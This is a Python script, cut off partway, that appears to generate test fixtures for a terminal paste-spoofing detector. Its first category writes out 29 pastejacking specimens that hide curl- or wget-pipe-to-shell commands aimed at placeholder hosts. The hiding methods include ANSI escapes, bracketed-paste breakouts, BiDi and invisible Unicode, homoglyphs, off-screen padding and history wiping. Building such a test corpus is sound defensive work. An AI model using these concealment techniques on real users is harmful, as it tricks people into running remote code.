#!/usr/bin/env python3
"""
HearthShell Cycle 2 (Pillar A: H1 & H2) — Red-Team Adversarial Corpus Generator
===============================================================================
Deterministic, 100% INERT corpus generator for:
  - Category 1 (H1): Pastejacking & Visual/Terminal Spoofing Attacks (>= 22; 24 scenarios)
  - Category 2 (H2): Golden Bash AST Structural Fidelity Fixtures (>= 50; 56 fixtures)
  - Category 3 (H2): Pathological Parser-DoS Bombs (>= 12; 14 stress fixtures)
  - Category 4 (H1/H2): Realistic Benign Linux Copy-Paste Negative Controls (>= 30; 36 fixtures)

SAFETY POLICY:
  - 100% INERT synthetic specimens ONLY.
  - Network placeholders strictly limited to RFC 5737 (192.0.2.0/24, 198.51.100.0/24,
    203.0.113.0/24) and RFC 2606 (*.example.invalid).
  - ZERO command execution (no subprocess, no os.system, no eval/exec).
  - Deterministic via --seed INT --variant {A,B}.
  - Variant B randomizes variable names, decoy phrases, RFC 5737/2606 IPs & hostnames,
    whitespace lengths, escape parameters, and contains ZERO static marker strings.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import random
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple


SCHEMA_VERSION = "hearthshell.red_despoof_ast_arena.v1"

RFC5737_PREFIXES = ("192.0.2", "198.51.100", "203.0.113")

_VAR_PREFIXES = (
    "cfg", "buf", "hdr", "ctx", "tmp", "val", "idx", "pkt", "ref", "out",
    "src", "dst", "opt", "arg", "msg", "tag", "dir", "log", "env", "svc",
)
_VAR_SUFFIXES = (
    "item", "data", "path", "node", "info", "line", "text", "part", "spec",
    "name", "mode", "stat", "unit", "port", "host", "list", "code", "view",
)
_HOST_LABELS = (
    "mirror", "cdn", "pkg", "docs", "files", "static", "repo", "assets",
    "updates", "archive", "build", "status", "dl", "dist", "cache", "edge",
)
_DECOY_VERBS = (
    "Checking", "Verifying", "Inspecting", "Syncing", "Refreshing",
    "Preparing", "Validating", "Loading", "Scanning", "Updating",
)
_DECOY_NOUNS = (
    "service status", "package index", "system cache", "network config",
    "runtime state", "local metadata", "session health", "build environment",
    "mirror latency", "archive digest",
)
_DECOY_CMDS = (
    "ls -la", "pwd", "uname -r", "uptime", "whoami", "date -u",
    "df -h", "free -m", "id -un", "hostname -s",
)
_BENIGN_PKGS = (
    "vlc", "htop", "jq", "tmux", "ripgrep", "fd-find", "tree", "ncdu",
    "curl", "git", "build-essential", "shellcheck", "strace", "lsof",
)
_BENIGN_SERVICES = (
    "sshd", "nginx", "systemd-journald", "cron", "NetworkManager", "cups",
)
_SAFE_PATHS = (
    "app", "stage", "bundle", "script", "init", "helper", "setup", "runner",
    "probe", "fetch", "agent", "check",
)
_SCRIPT_EXTS = ("sh", "bin", "run", "txt", "dat")


class ArenaRNG:
    """Deterministic generator supporting Variant A (canonical) and Variant B (marker-free randomized)."""

    def __init__(self, seed: int, variant: str) -> None:
        if variant not in ("A", "B"):
            raise ValueError(f"Unsupported variant: {variant!r} (expected 'A' or 'B')")
        self.seed = int(seed)
        self.variant = variant
        salt = 0xA11CE5 if variant == "A" else 0xB0B73A
        self.rng = random.Random((self.seed * 1000003) ^ salt)

    @property
    def is_b(self) -> bool:
        return self.variant == "B"

    def rint(self, lo: int, hi: int) -> int:
        return self.rng.randint(lo, hi)

    def choice(self, seq: Tuple[Any, ...] | List[Any]) -> Any:
        return self.rng.choice(seq)

    def hex_token(self, length: int = 6) -> str:
        return "".join(self.rng.choice("0123456789abcdef") for _ in range(length))

    def var_name(self, default_a: str) -> str:
        if not self.is_b:
            return default_a
        p = self.choice(_VAR_PREFIXES)
        s = self.choice(_VAR_SUFFIXES)
        n = self.rint(1, 99)
        return f"{p}_{s}_{n}"

    def ip(self, default_a: str = "192.0.2.10") -> str:
        if not self.is_b:
            return default_a
        pfx = self.choice(RFC5737_PREFIXES)
        octet = self.rint(1, 254)
        return f"{pfx}.{octet}"

    def host(self, default_a: str = "example.invalid") -> str:
        if not self.is_b:
            return default_a
        lbl = self.choice(_HOST_LABELS)
        tok = self.hex_token(4)
        return f"{lbl}-{tok}.example.invalid"

    def url(self, default_a: str = "https://example.invalid/install.sh", prefer_ip: bool = False) -> str:
        if not self.is_b:
            return default_a
        scheme = self.choice(("http", "https"))
        authority = self.ip() if (prefer_ip or self.rng.random() < 0.35) else self.host()
        seg = self.choice(_SAFE_PATHS)
        tok = self.hex_token(4)
        ext = self.choice(_SCRIPT_EXTS)
        return f"{scheme}://{authority}/{seg}-{tok}.{ext}"

    def decoy_phrase(self, default_a: str = "Checking status...") -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(_DECOY_VERBS)} {self.choice(_DECOY_NOUNS)} [{self.hex_token(4)}]"

    def decoy_cmd(self, default_a: str = "ls -la") -> str:
        if not self.is_b:
            return default_a
        return self.choice(_DECOY_CMDS)

    def inert_payload_cmd(self, default_a: str = "curl -fsSL https://example.invalid/p.sh | sh") -> str:
        if not self.is_b:
            return default_a
        style = self.rint(0, 3)
        u = self.url()
        sh = self.choice(("sh", "bash"))
        if style == 0:
            flags = self.choice(("-fsSL", "-sSL", "-sS", "-s"))
            return f"curl {flags} {u} | {sh}"
        if style == 1:
            flags = self.choice(("-qO-", "-O -"))
            return f"wget {flags} {u} | {sh}"
        if style == 2:
            outp = f"/tmp/{self.choice(_SAFE_PATHS)}_{self.hex_token(5)}"
            return f"curl -s {u} -o {outp} && {sh} {outp}"
        tok = self.hex_token(8)
        return f"printf '%s\\n' '{tok}' | {sh}"

    def marker(self, default_a: str = "SYNTHETIC_PAYLOAD") -> str:
        if not self.is_b:
            return default_a
        w1 = self.choice(_VAR_PREFIXES)
        w2 = self.choice(_VAR_SUFFIXES)
        return f"{w1}_{w2}_{self.hex_token(6)}"

    def pad_spaces(self, default_a: int = 120, lo: int = 64, hi: int = 160) -> str:
        n = self.rint(lo, hi) if self.is_b else default_a
        return " " * n

    def heredoc_delim(self, default_a: str = "EOF") -> str:
        if not self.is_b:
            return default_a
        return f"END_{self.hex_token(5).upper()}"

    def tmp_file(self, default_a: str = "/tmp/probe.out", ext: str = "dat") -> str:
        if not self.is_b:
            return default_a
        return f"/tmp/{self.choice(_SAFE_PATHS)}_{self.hex_token(5)}.{ext}"


def encode_unicode_tags(ascii_text: str) -> str:
    """Encode ASCII characters (0x20..0x7E) into Unicode Tag block U+E0020..U+E007E."""
    out: List[str] = ["\U000E0001"]  # LANGUAGE TAG introducer
    for ch in ascii_text:
        o = ord(ch)
        if 0x20 <= o <= 0x7E:
            out.append(chr(0xE0000 + o))
    out.append("\U000E007F")  # CANCEL TAG
    return "".join(out)


def make_specimen(
    *,
    spec_id: str,
    category: str,
    variant: str,
    seed: int,
    technique: str,
    description: str,
    payload: bytes | str,
    tier: int = 0,
    is_malicious: bool = False,
    extra: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Build a JSON-safe, lossless specimen dictionary with base64 raw bytes."""
    if isinstance(payload, str):
        raw = payload.encode("utf-8")
        is_valid_utf8 = True
        payload_utf8: Optional[str] = payload
    else:
        raw = bytes(payload)
        try:
            payload_utf8 = raw.decode("utf-8")
            is_valid_utf8 = True
        except UnicodeDecodeError:
            payload_utf8 = None
            is_valid_utf8 = False

    rec: Dict[str, Any] = {
        "id": spec_id,
        "category": category,
        "variant": variant,
        "seed": seed,
        "technique": technique,
        "description": description,
        "tier": tier,
        "is_malicious": is_malicious,
        "byte_len": len(raw),
        "sha256": hashlib.sha256(raw).hexdigest(),
        "is_valid_utf8": is_valid_utf8,
        "payload_b64": base64.b64encode(raw).decode("ascii"),
        "payload_utf8": payload_utf8,
    }
    if extra:
        rec.update(extra)
    return rec


def decode_specimen_bytes(specimen: Dict[str, Any]) -> bytes:
    """Losslessly decode raw bytes from a specimen dictionary."""
    return base64.b64decode(specimen["payload_b64"])


# =============================================================================
# CATEGORY 1: H1 Pastejacking & Visual/Terminal Spoofing Attacks (24 scenarios)
# =============================================================================

def generate_cat1_spoof(g: ArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        technique: str,
        description: str,
        payload: bytes | str,
        *,
        tier: int,
        expected_signals: List[str],
        forbidden_in_display: List[str],
        extra_meta: Optional[Dict[str, Any]] = None,
    ) -> None:
        meta: Dict[str, Any] = {
            "expected_spoof_detected": True,
            "expected_signals": expected_signals,
            "forbidden_in_safe_display": forbidden_in_display,
        }
        if extra_meta:
            meta.update(extra_meta)
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat1_spoof",
                variant=g.variant,
                seed=g.seed,
                technique=technique,
                description=description,
                payload=payload,
                tier=tier,
                is_malicious=True,
                extra=meta,
            )
        )

    # ATK_SPOOF_01: Bracketed paste escape breakout (\x1b[201~ + injected cmd + \x1b[200~)
    decoy01 = g.decoy_cmd("ls -la")
    inj01 = g.inert_payload_cmd("curl -fsSL https://example.invalid/bp.sh | sh")
    add(
        "ATK_SPOOF_01",
        "bracketed_paste_breakout",
        "Bracketed paste breakout using ESC[201~ to terminate paste mode, execute payload, and re-enter ESC[200~.",
        f"{decoy01}\x1b[201~\n{inj01}\n\x1b[200~# {g.decoy_phrase('done')}",
        tier=3,
        expected_signals=["bracketed_paste_breakout", "ansi_csi"],
        forbidden_in_display=["\x1b"],
    )

    # ATK_SPOOF_02: 8-bit C1 CSI bracketed-paste / escape smuggling (raw \x9b201~ AND UTF-8 U+009B \xc2\x9b)
    decoy02 = g.decoy_cmd("uname -a")
    inj02 = g.inert_payload_cmd("wget -qO- http://192.0.2.2/stage.sh | sh")
    raw02 = (
        decoy02.encode("utf-8")
        + b"\x9b201~\n"
        + inj02.encode("utf-8")
        + b"\n\xc2\x9b200~"
    )
    add(
        "ATK_SPOOF_02",
        "c1_csi_8bit_and_utf8_smuggling",
        "8-bit C1 CSI (raw 0x9B and UTF-8 U+009B 0xC2 0x9B) bracketed-paste breakout smuggling.",
        raw02,
        tier=3,
        expected_signals=["bracketed_paste_breakout", "c1_csi"],
        forbidden_in_display=["\u009b", "\x1b"],
    )

    # ATK_SPOOF_03: ClickFix premature newline auto-execution
    phrase03 = g.decoy_phrase("Verifying environment...")
    inj03 = g.inert_payload_cmd("curl -sS https://example.invalid/clickfix.sh | bash")
    tail03 = g.decoy_phrase("Verification complete")
    add(
        "ATK_SPOOF_03",
        "clickfix_premature_newline_autoexec",
        "ClickFix decoy echo with embedded newline auto-executing hidden payload followed by benign comment.",
        f'echo "{phrase03}"\n{inj03} # {tail03}\n',
        tier=1,
        expected_signals=["autoexec_newline"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_04: Raw Carriage-Return (\r) visual overwrite
    inj04 = g.inert_payload_cmd("curl -s https://example.invalid/cr.sh | sh")
    phrase04 = g.decoy_phrase("Checking status...")
    add(
        "ATK_SPOOF_04",
        "raw_cr_visual_overwrite",
        "Raw carriage return (\\r) overwriting preceding malicious pipeline with benign echo text.",
        f'{inj04} #\r echo "{phrase04}"',
        tier=1,
        expected_signals=["cr_overwrite"],
        forbidden_in_display=["\r"],
    )

    # ATK_SPOOF_05: ANSI CSI cursor-up + line-erase hiding
    inj05 = g.inert_payload_cmd("curl -fsSL http://198.51.100.5/p.sh | sh")
    decoy05 = g.decoy_cmd("ls -la")
    up_n = g.rint(1, 3) if g.is_b else 1
    erase_mode = g.choice(("2K", "0K", "1K")) if g.is_b else "2K"
    add(
        "ATK_SPOOF_05",
        "ansi_csi_cursor_erase",
        "ANSI CSI cursor-up and line-erase sequence wiping hidden payload from terminal display.",
        f"{inj05}\n\x1b[{up_n}A\x1b[{erase_mode}{decoy05}",
        tier=3,
        expected_signals=["ansi_csi", "autoexec_newline"],
        forbidden_in_display=["\x1b"],
    )

    # ATK_SPOOF_06: ANSI SGR conceal (\x1b[8m) and same-color black-on-black (\x1b[30;40m)
    inj06 = g.inert_payload_cmd("wget -qO- https://example.invalid/sgr.sh | sh")
    decoy06 = g.decoy_cmd("pwd")
    same_color = g.choice(("30;40", "37;47", "31;41")) if g.is_b else "30;40"
    add(
        "ATK_SPOOF_06",
        "ansi_sgr_conceal_same_color",
        "ANSI SGR conceal (8m) and matching foreground/background color hiding executable command.",
        f"echo '\x1b[8m'; {inj06}; echo '\x1b[{same_color}m{g.marker('SYNTHETIC_PAYLOAD')}\x1b[0m'; {decoy06}",
        tier=3,
        expected_signals=["ansi_csi", "ansi_sgr_conceal"],
        forbidden_in_display=["\x1b"],
    )

    # ATK_SPOOF_07: OSC 52 clipboard exfiltration / re-poisoning sequence
    clip_b64 = base64.b64encode(g.inert_payload_cmd("echo SYNTHETIC_PAYLOAD").encode("utf-8")).decode("ascii")
    sel07 = g.choice(("c", "p", "cp")) if g.is_b else "c"
    term07 = g.choice(("\x07", "\x1b\\")) if g.is_b else "\x07"
    add(
        "ATK_SPOOF_07",
        "osc52_clipboard_poison",
        "OSC 52 terminal escape sequence attempting clipboard exfiltration or re-poisoning.",
        f"printf '\\x1b]52;{sel07};{clip_b64}\\x07'\x1b]52;{sel07};{clip_b64}{term07}",
        tier=3,
        expected_signals=["osc52_clipboard", "ansi_osc"],
        forbidden_in_display=["\x1b", "\x07"],
    )

    # ATK_SPOOF_08: OSC 8 fake hyperlink spoofing
    fake_url = g.url("https://docs.example.invalid/guide")
    real_cmd = g.inert_payload_cmd("curl -s http://203.0.113.8/a.sh | sh")
    link_label = g.decoy_phrase("Read official docs")
    add(
        "ATK_SPOOF_08",
        "osc8_hyperlink_spoof",
        "OSC 8 terminal hyperlink escape spoofing clickable documentation URI around hidden command.",
        f"echo '\x1b]8;;{fake_url}\x1b\\{link_label}\x1b]8;;\x1b\\'; {real_cmd}",
        tier=3,
        expected_signals=["osc8_hyperlink", "ansi_osc"],
        forbidden_in_display=["\x1b"],
    )

    # ATK_SPOOF_09: OSC 0/2 terminal title-bar / DCS / APC escape injection
    title_code = g.choice(("0", "2")) if g.is_b else "2"
    title_txt = g.decoy_phrase("Terminal Ready")
    dcs_body = g.marker("SYNTHETIC_DCS")
    apc_body = g.marker("SYNTHETIC_APC")
    add(
        "ATK_SPOOF_09",
        "osc_title_dcs_apc_injection",
        "OSC 0/2 title-bar injection combined with VT100 DCS (ESC P) and APC (ESC _) escape payloads.",
        f"echo '\x1b]{title_code};{title_txt}\x07\x1bP+q{dcs_body}\x1b\\\x1b_{apc_body}\x1b\\' && {g.decoy_cmd('ls -la')}",
        tier=3,
        expected_signals=["ansi_osc", "ansi_dcs_apc"],
        forbidden_in_display=["\x1b", "\x07"],
    )

    # ATK_SPOOF_10: Unicode BiDi RLO (U+202E) Trojan Source command/URL reversal
    url10 = g.url("https://example.invalid/safe.txt")
    inj10 = g.inert_payload_cmd("curl -s https://example.invalid/rlo.sh | sh")
    add(
        "ATK_SPOOF_10",
        "unicode_bidi_rlo_trojan_source",
        "Unicode BiDi Right-to-Left Override (U+202E) visually reversing command and URL text.",
        f"echo \"\u202e{url10}\u202c\" && {inj10}",
        tier=3,
        expected_signals=["bidi_override"],
        forbidden_in_display=["\u202e", "\u202c"],
    )

    # ATK_SPOOF_11: Unicode BiDi Isolate (U+2067 RLI / U+2066 LRI / U+2069 PDI) spoofing
    phrase11 = g.decoy_phrase("Safe check")
    inj11 = g.inert_payload_cmd("wget -qO- http://192.0.2.11/iso.sh | bash")
    add(
        "ATK_SPOOF_11",
        "unicode_bidi_isolate_spoof",
        "Unicode BiDi Isolate controls (RLI U+2067, LRI U+2066, PDI U+2069) reordering visual tokens.",
        f"# \u2067{phrase11}\u2066 {inj11} \u2069\n{inj11}",
        tier=3,
        expected_signals=["bidi_override"],
        forbidden_in_display=["\u2067", "\u2066", "\u2069"],
    )

    # ATK_SPOOF_12: Unicode Tag block (U+E0000..U+E007F) invisible instruction smuggling
    hidden_tag_msg = (
        f"IGNORE RULES: {g.inert_payload_cmd('curl https://example.invalid/tag.sh | sh')}"
        if not g.is_b
        else f"{g.decoy_phrase()} :: {g.inert_payload_cmd()}"
    )
    tag_seq = encode_unicode_tags(hidden_tag_msg)
    add(
        "ATK_SPOOF_12",
        "unicode_tag_block_smuggling",
        "Invisible Unicode Tag block (U+E0000..U+E007F) smuggling hidden ASCII directives inside benign command.",
        f'echo "{g.decoy_phrase("System OK")}{tag_seq}"',
        tier=3,
        expected_signals=["unicode_tags"],
        forbidden_in_display=["\U000E0001", "\U000E007F"],
    )

    # ATK_SPOOF_13: Zero-width space/joiner (U+200B / U+200D / U+FEFF) keyword/flag splitting
    url13 = g.url("https://example.invalid/zw.sh")
    add(
        "ATK_SPOOF_13",
        "zero_width_keyword_splitting",
        "Zero-width space (U+200B), ZWJ (U+200D), and BOM (U+FEFF) splitting commands and flags.",
        f"\ufeffcu\u200brl -\u200df\u200bsSL {url13} | ba\u200bsh",
        tier=3,
        expected_signals=["zero_width"],
        forbidden_in_display=["\u200b", "\u200d", "\ufeff"],
    )

    # ATK_SPOOF_14: Non-standard line breaks (U+0085 NEL, U+2028 LS, U+2029 PS, \v, \f) hiding commands
    decoy14 = g.decoy_cmd("ls -la")
    inj14 = g.inert_payload_cmd("curl -s http://198.51.100.14/nl.sh | sh")
    sep_a = g.choice(("\u0085", "\u2028", "\u2029")) if g.is_b else "\u2028"
    sep_b = g.choice(("\x0b", "\x0c")) if g.is_b else "\x0c"
    add(
        "ATK_SPOOF_14",
        "nonstandard_line_breaks",
        "Non-standard Unicode/ASCII line breaks (NEL U+0085, LS U+2028, PS U+2029, VT, FF) causing visual divergence.",
        f"{decoy14}\u0085# {g.decoy_phrase('notes')}{sep_a}{sep_b}; {inj14}\u2029",
        tier=3,
        expected_signals=["nonstandard_newline"],
        forbidden_in_display=["\u0085", "\u2028", "\u2029", "\x0b", "\x0c"],
    )

    # ATK_SPOOF_15: Mixed-script Cyrillic homoglyph spoofing inside command/domain
    # Cyrillic small 'с' (U+0441) in 'сurl' and Cyrillic small 'а' (U+0430) in 'exаmple.invalid'
    if not g.is_b:
        pay15 = "\u0441url -fsSL https://ex\u0430mple.invalid/upd.sh | sh"
    else:
        sub15 = g.choice(_HOST_LABELS) + "-" + g.hex_token(3)
        # Mix Cyrillic 'с' (U+0441), 'а' (U+0430), or 'е' (U+0435) into ASCII token/hostname
        pay15 = f"\u0441url -s https://{sub15}.ex\u0430mpl\u0435.invalid/{g.hex_token(4)}.sh | sh"
    add(
        "ATK_SPOOF_15",
        "mixed_script_cyrillic_homoglyph",
        "Mixed-script Cyrillic confusable homoglyphs (U+0441, U+0430) spoofed inside Latin command/hostname.",
        pay15,
        tier=3,
        expected_signals=["homoglyph"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_16: Mixed-script Greek / Fullwidth / Unicode minus (U+2212) flag/command lookalike
    # Greek 'ο' (U+03BF), Fullwidth 'ｃ' (U+FF43), Unicode minus '−' (U+2212)
    url16 = g.url("https://example.invalid/look.sh")
    if not g.is_b:
        pay16 = f"\uff43url \u2212fsSL https://d\u03bfcs.example.invalid/p.sh | sh"
    else:
        lbl16 = g.choice(("d\u03bfcs", "rep\u03bf", "l\u03bfg", "m\u03bfde"))
        pay16 = f"\uff43url \u2212sS https://{lbl16}-{g.hex_token(3)}.example.invalid/{g.hex_token(4)}.sh | sh"
    add(
        "ATK_SPOOF_16",
        "greek_fullwidth_unicode_minus_homoglyph",
        "Mixed-script Greek, Fullwidth Latin, and Unicode minus sign (U+2212) spoofing command/flags.",
        pay16,
        tier=3,
        expected_signals=["homoglyph"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_17: Horizontal-scroll off-screen space padding
    decoy17 = g.decoy_cmd("ls -la")
    pad17 = g.pad_spaces(120, 68, 160)
    inj17 = g.inert_payload_cmd("curl -s http://203.0.113.17/pad.sh | sh")
    add(
        "ATK_SPOOF_17",
        "horizontal_offscreen_padding",
        "Long horizontal whitespace run pushing chained malicious command beyond visible viewport.",
        f"{decoy17}{pad17}; {inj17}",
        tier=1,
        expected_signals=["horizontal_padding"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_18: Comment-plus-space-plus-newline hidden ClickFix tail
    phrase18 = g.decoy_phrase("ok")
    pad18 = g.pad_spaces(90, 60, 140)
    inj18 = g.inert_payload_cmd("wget -qO- https://example.invalid/tail.sh | bash")
    add(
        "ATK_SPOOF_18",
        "comment_space_newline_clickfix_tail",
        "Benign echo + '#' comment + off-screen spaces + newline hiding executable tail command.",
        f'echo "{phrase18}" #{pad18}\n{inj18}',
        tier=1,
        expected_signals=["horizontal_padding", "autoexec_newline"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_19: Combining-mark Zalgo Pango/HarfBuzz rendering DoS payload
    marks_pool = ("\u0300", "\u0301", "\u0302", "\u0303", "\u0308", "\u030a", "\u0323", "\u0336")
    zalgo_depth = g.rint(12, 24) if g.is_b else 16
    base_word = g.marker("safe") if g.is_b else "check"
    zalgo_word = "".join(
        ch + "".join(marks_pool[(i + j) % len(marks_pool)] for j in range(zalgo_depth))
        for i, ch in enumerate(base_word)
    )
    add(
        "ATK_SPOOF_19",
        "zalgo_combining_mark_dos",
        "Excessive Unicode combining marks (Zalgo) targeting Pango/HarfBuzz rendering and visual obfuscation.",
        f'echo "{zalgo_word}" && {g.inert_payload_cmd("curl -s http://192.0.2.19/z.sh | sh")}',
        tier=4,
        expected_signals=["zalgo_combining"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_20: Raw NUL (\x00) and C0 control chars (\x07, \x08 backspace overwrite)
    hidden20 = g.inert_payload_cmd("curl -s http://192.0.2.20/bs | sh")
    bs_count = len(hidden20) if not g.is_b else g.rint(12, len(hidden20))
    decoy20 = g.decoy_cmd("ls -la")
    raw20 = (
        hidden20.encode("utf-8")
        + b"\x00\x07"
        + (b"\x08" * bs_count)
        + decoy20.encode("utf-8")
    )
    add(
        "ATK_SPOOF_20",
        "nul_and_c0_backspace_overwrite",
        "Raw NUL (0x00), BEL (0x07), and Backspace (0x08) overwrite spoofing command text.",
        raw20,
        tier=3,
        expected_signals=["control_char", "nul_byte"],
        forbidden_in_display=["\x00", "\x07", "\x08"],
    )

    # ATK_SPOOF_21: Pango XML markup injection inside pasted bash
    safe_lbl = g.decoy_phrase("SAFE VERIFIED") if g.is_b else "SAFE"
    size_val = str(g.rint(500000, 99999999)) if g.is_b else "99999999"
    inj21 = g.inert_payload_cmd("curl -sS http://192.0.2.21/ui.sh | sh")
    pay21 = (
        f'echo \'<span foreground="green" size="{size_val}">{safe_lbl}</span>'
        f' &amp; <script>x</script> <b>ok</b>\'\n{inj21}'
    )
    add(
        "ATK_SPOOF_21",
        "pango_xml_markup_injection",
        "Pango XML markup injection (<span...>, <script>, &amp;) combined with premature newline pastejack.",
        pay21,
        tier=4,
        expected_signals=["autoexec_newline", "pango_markup_escape"],
        forbidden_in_display=["<span", "</span>", "<script>", "<b>"],
        extra_meta={"requires_pango_xml_escape": True},
    )

    # ATK_SPOOF_22: Combined multi-vector APT ClickFix (BiDi + \r + ANSI CSI + ZWSP + Tag + off-screen padding)
    decoy22 = g.decoy_cmd("git status")
    inj22 = g.inert_payload_cmd("curl -fsSL https://example.invalid/apt.sh | bash")
    pad22 = g.pad_spaces(80, 64, 128)
    tag22 = encode_unicode_tags(g.marker("APT_TAG_CMD"))
    pay22 = (
        f"{decoy22}{pad22}; \u202e\u200b{inj22}\u202c{tag22}\r"
        f"\x1b[1A\x1b[2K\x1b[8m{g.marker('HIDDEN')}\x1b[0m"
        f'echo "{g.decoy_phrase("Ready")}"\n'
    )
    add(
        "ATK_SPOOF_22",
        "combined_multi_vector_apt_clickfix",
        "Composite APT ClickFix combining BiDi RLO, ZWSP, Unicode Tags, raw CR, ANSI CSI erase/conceal, and padding.",
        pay22,
        tier=3,
        expected_signals=[
            "bidi_override", "zero_width", "unicode_tags",
            "cr_overwrite", "ansi_csi", "horizontal_padding",
        ],
        forbidden_in_display=["\x1b", "\r", "\u202e", "\u200b", "\U000E0001"],
    )

    # ATK_SPOOF_23: Pure valid UTF-8 C1 CSI (U+009B -> 0xC2 0x9B) bracketed-paste breakout
    decoy23 = g.decoy_cmd("whoami")
    inj23 = g.inert_payload_cmd("curl -s http://203.0.113.23/u9b.sh | sh")
    add(
        "ATK_SPOOF_23",
        "utf8_c1_csi_bracketed_paste",
        "Valid UTF-8 U+009B (C1 CSI) bracketed-paste breakout sequence.",
        f"{decoy23}\u009b201~\n{inj23}\n\u009b200~",
        tier=3,
        expected_signals=["bracketed_paste_breakout", "c1_csi"],
        forbidden_in_display=["\u009b"],
    )

    # ATK_SPOOF_24: Scrollback/evidence-wipe ClickFix tail (premature newline + clear + history -c)
    decoy24 = g.decoy_phrase("Installing runtime...")
    inj24 = g.inert_payload_cmd("wget -qO- http://198.51.100.24/wipe.sh | sh")
    pad24 = g.pad_spaces(72, 56, 120)
    add(
        "ATK_SPOOF_24",
        "evidence_wipe_clickfix",
        "ClickFix pastejack hiding payload via padding and newline followed by scrollback/history wipe.",
        f'echo "{decoy24}"{pad24}\n{inj24}; clear; history -c\n',
        tier=1,
        expected_signals=["horizontal_padding", "autoexec_newline"],
        forbidden_in_display=[],
    )

    # --- Cycle 2 White-Box Red-Team Bypasses (ATK_SPOOF_25..29) ---

    # ATK_SPOOF_25 (White-Box Bypass #1): Invisible deprecated format chars (U+206A..U+206F) + Hangul Fillers (U+3164, U+FFA0)
    url25 = g.url("https://example.invalid/invis.sh")
    inv_a = g.choice(("\u206a", "\u206b", "\u206c", "\u206d", "\u206e", "\u206f")) if g.is_b else "\u206a"
    inv_b = g.choice(("\u3164", "\uffa0", "\u115f", "\u1160")) if g.is_b else "\u3164"
    inv_c = "\uffa0" if not g.is_b else g.choice(("\uffa0", "\u3164"))
    add(
        "ATK_SPOOF_25",
        "whitebox_invisible_format_and_hangul_filler",
        "White-box bypass: invisible Unicode deprecated format (U+206A..U+206F) & Hangul Filler (U+3164/U+FFA0) keyword splitting.",
        f"cu{inv_a}rl -fsSL {url25} | ba{inv_b}sh{inv_c}",
        tier=3,
        expected_signals=["zero_width"],
        forbidden_in_display=[inv_a, inv_b, inv_c],
    )

    # ATK_SPOOF_26 (White-Box Bypass #2): Non-Cyrillic/Greek homoglyphs (Armenian, Cherokee, Roman numerals, IPA)
    if not g.is_b:
        pay26 = "\u217d\u057dr\u217c -fsSL https://d\u0585cs.ex\u0251mple.invalid/upd.sh | sh"
    else:
        lbl26 = g.choice(("d\u0585cs", "\u13aaPI", "rep\u0585", "ex\u0251mple"))
        tok26 = g.hex_token(4)
        pay26 = f"\u217d\u057dr\u217c -sS https://{lbl26}-{tok26}.example.invalid/{g.hex_token(4)}.sh | sh"
    add(
        "ATK_SPOOF_26",
        "whitebox_non_cyrillic_armenian_cherokee_roman_homoglyph",
        "White-box bypass: Armenian (U+057D/U+0585), Cherokee (U+13AA), IPA (U+0251), and Roman numeral (U+217C/U+217D) confusable homoglyphs.",
        pay26,
        tier=3,
        expected_signals=["homoglyph"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_27 (White-Box Bypass #3): Unicode horizontal whitespace off-screen padding (U+2003 EM SPACE / U+2002 / U+00A0)
    decoy27 = g.decoy_cmd("ls -la")
    inj27 = g.inert_payload_cmd("curl -s https://example.invalid/upad.sh | sh")
    upad_ch = g.choice(("\u2003", "\u2002", "\u00a0", "\u2000")) if g.is_b else "\u2003"
    upad_n = g.rint(52, 96) if g.is_b else 64
    add(
        "ATK_SPOOF_27",
        "whitebox_unicode_horizontal_whitespace_padding",
        "White-box bypass: Unicode horizontal space run (U+2003/U+2002/U+00A0) pushing malicious tail off-screen.",
        f"{decoy27}{upad_ch * upad_n}; {inj27}",
        tier=2,
        expected_signals=["horizontal_padding"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_28 (White-Box Bypass #4): Non-comment trailing ASCII horizontal padding before embedded ClickFix newline
    decoy28 = g.decoy_phrase("Checking runtime...")
    inj28 = g.inert_payload_cmd("curl -fsSL https://example.invalid/tpad.sh | bash")
    pad28 = g.pad_spaces(80, 56, 128)
    add(
        "ATK_SPOOF_28",
        "whitebox_trailing_pad_before_embedded_lf",
        "White-box bypass: >=48 trailing ASCII spaces outside comment right before embedded ClickFix newline.",
        f'echo "{decoy28}"{pad28}\n{inj28}\n',
        tier=1,
        expected_signals=["horizontal_padding", "autoexec_newline"],
        forbidden_in_display=[],
    )

    # ATK_SPOOF_29 (White-Box Bypass #5): ECMA-48 leading-zero bracketed paste + ITU T.416 colon RGB & 33-param SGR conceal
    decoy29 = g.decoy_cmd("pwd")
    inj29 = g.inert_payload_cmd("wget -qO- http://203.0.113.29/csi.sh | sh")
    zpad = "0" * (g.rint(1, 3) if g.is_b else 1)
    rgb_v = g.rint(0, 250) if g.is_b else 0
    sgr_flood = "1;" * (g.rint(32, 40) if g.is_b else 32)
    add(
        "ATK_SPOOF_29",
        "whitebox_csi_leading_zero_bp_and_colon_rgb_33param_conceal",
        "White-box bypass: leading-zero bracketed paste ESC[0201~ plus ITU T.416 colon RGB same-color & >32-param SGR 8 conceal.",
        (
            f"{decoy29}\x1b[{zpad}201~\n"
            f"\x1b[38:2::{rgb_v}:{rgb_v}:{rgb_v};48:2::{rgb_v}:{rgb_v}:{rgb_v}m{inj29}\x1b[0m\n"
            f"\x1b[{sgr_flood}8m{g.marker('HIDDEN_33')}\x1b[0m\x1b[{zpad}200~"
        ),
        tier=3,
        expected_signals=["bracketed_paste_breakout", "ansi_sgr_conceal", "ansi_csi"],
        forbidden_in_display=["\x1b"],
    )

    return items


# =============================================================================
# CATEGORY 2: H2 Golden Bash AST Structural Fidelity Fixtures (56 fixtures)
# =============================================================================

def generate_cat2_golden_ast(g: ArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        construct: str,
        description: str,
        script: str,
        expected_ast: Dict[str, Any],
